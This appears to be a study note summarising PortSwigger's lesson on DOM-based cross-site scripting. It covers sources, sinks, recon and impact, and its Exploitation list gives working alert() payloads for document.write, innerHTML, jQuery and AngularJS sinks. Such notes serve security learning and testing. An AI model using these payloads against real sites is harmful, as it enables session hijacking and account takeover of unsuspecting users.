# Note: DOM-based XSS (PS)

- **Vuln type / sub-variant**: DOM XSS (pure client-side; plus reflected-DOM and stored-DOM), incl. jQuery and AngularJS sinks.
- **Target type**: SPAs, pages that render URL data client-side, jQuery/Angular apps.
- **Recon signal**: A URL marker (location.search/hash) appears in the LIVE DOM (devtools, not View Source); or a source reference in JS traced to a sink via the debugger; DOM Invader flags source->sink.
- **Root cause**: Source (window.location, etc.) reaches a code-exec sink (eval/innerHTML/document.write) unsafely.
- **Exploitation**:
  - document.write sink: `<script>alert(document.domain)</script>` (close surrounding context, e.g. inside a <select>).
  - innerHTML sink: `<img src=1 onerror=alert(document.domain)>` (no <script>/svg onload on modern browsers).
  - jQuery attr() href from returnUrl: `?returnUrl=javascript:alert(document.domain)` (fires on click).
  - jQuery $() selector + location.hash via hashchange: trigger with `<iframe src="//vuln#" onload="this.src+='<img src=1 onerror=alert(1)>'">`.
  - AngularJS ng-app: `{{constructor.constructor('alert(1)')()}}` (no angle brackets needed).
  - Reflected DOM XSS: server echoes param into a JS string that hits eval; Stored DOM XSS: stored data into innerHTML.
- **Bypasses**: Browser URL-encoding of location.search/hash may block; use fragment or alternate sources; context-aware breakout.
- **Impact**: Arbitrary JS in victim session -> account takeover, PII exfil, CSRF.
- **Lesson**: Trace each source to each sink individually; the sink's context dictates the payload.
- **Source**: DOM-based XSS, PortSwigger, https://portswigger.net/web-security/cross-site-scripting/dom-based, 2026-12-24.
